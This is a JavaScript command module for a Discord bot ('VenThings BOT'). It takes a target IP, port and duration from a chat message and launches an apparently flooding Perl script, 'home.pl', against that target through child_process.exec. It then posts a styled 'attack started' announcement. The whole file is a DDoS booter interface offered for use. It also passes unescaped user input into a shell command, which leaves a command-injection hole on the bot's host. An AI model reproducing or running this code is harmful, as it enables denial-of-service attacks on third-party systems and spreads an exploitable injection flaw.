const Discord = require("discord.js");

exports.run = async (client, message, args) => {

const host = message.content.split (" ")[1]
const port = message.content.split (" ")[2]
const duration = message.content.split (" ")[3]
const ayarlar = require('../ayarlar.json');
var room = ayarlar.commandroom;

if (message.channel.id != room) {
	return;
  }

// Example command
if(!args[0]) {
	const embed1 = new Discord.MessageEmbed()
	.setColor('RANDOM')
	.setTitle('WARRING')
	.setDescription("`Ex ;home 1.1.1.1 80 60`")
	.setFooter("Please do not attack government server!")
	message.channel.send(embed1);
	return;
	}

// Command attack
var exec = require('child_process').exec
exec(`perl home.pl ${host} ${port} 65500 ${duration}`, (error, stdout, stderr) => {
});

// Start Attacking
setTimeout(function(){ 
    console.log('Start Attacking ID Discord:' +  message.guild.id)

const embed = new Discord.MessageEmbed()
	.setColor('RANDOM')
	.setTitle('🚀 **VenThings BOT** 🚀')
	.setTimestamp()
  .setDescription("**𝓟𝓵𝓪𝓷**: `VIP 👨` \n **𝓣𝓪𝓻𝓰𝓮𝓽** : `" + host + "` \n **𝓟𝓸𝓻𝓽** : `" + port + "` \n **𝓜𝓮𝓽𝓱𝓸𝓭** : `HOME 💣` \n **𝓣𝓲𝓶𝓮** : `" + duration + "`")
	.setFooter('© Developer: VenThings#3280', client.user.avatarURL)
	.setTimestamp()
	.setImage(attackgif)
	.setThumbnail("")
 message.channel.send(embed);
 }, 5000); //time in milliseconds 1000 milliseconds = 1 seconds

// Attack Gif
var gifler = ["https://cdn.discordapp.com/attachments/1377691446261452841/1377999913807253534/image.png?ex=6846df6d&is=68458ded&hm=19883dfdfad374603b9b877f37276c657bf24e9277083c93df7ce417edc27df5&", "https://cdn.discordapp.com/attachments/1377691446261452841/1377999913807253534/image.png?ex=6846df6d&is=68458ded&hm=19883dfdfad374603b9b877f37276c657bf24e9277083c93df7ce417edc27df5&"];
    var attackgif = gifler[Math.floor((Math.random() * gifler.length))];

// Verify Gif
var gify = ["https://cdn.discordapp.com/attachments/1377691446261452841/1377999913807253534/image.png?ex=6846df6d&is=68458ded&hm=19883dfdfad374603b9b877f37276c657bf24e9277083c93df7ce417edc27df5&"];
		var loadinggif = gify[Math.floor((Math.random() * gify.length))];

// Start Verify
console.log('Start Verify ID Discord:' +  message.guild.id)
const embed = new Discord.MessageEmbed()
	.setColor('RANDOM')
	.setTitle('🚀 **VenThings BOT** 🚀')
	.setTimestamp()
	.setDescription("**► 𝓟𝓵𝓮𝓪𝓼𝓮 𝔀𝓪𝓲𝓽 𝓯𝓸𝓻 𝓿𝓮𝓻𝓲𝓯𝓲𝓬𝓪𝓽𝓲𝓸𝓷 **")
	.setFooter('© Developer: Karasko</>', client.user.avatarURL)
	.setTimestamp()
	.setImage(loadinggif)
	.setThumbnail("")
 message.channel.send(embed);
  }


exports.conf = {
  enabled: true,
  guildOnly: false,
  aliases: ['home'],
  permLevel: 0
}

exports.help = {
  name: 'home',
  description: 'bot333',
  usage: 'home'
}
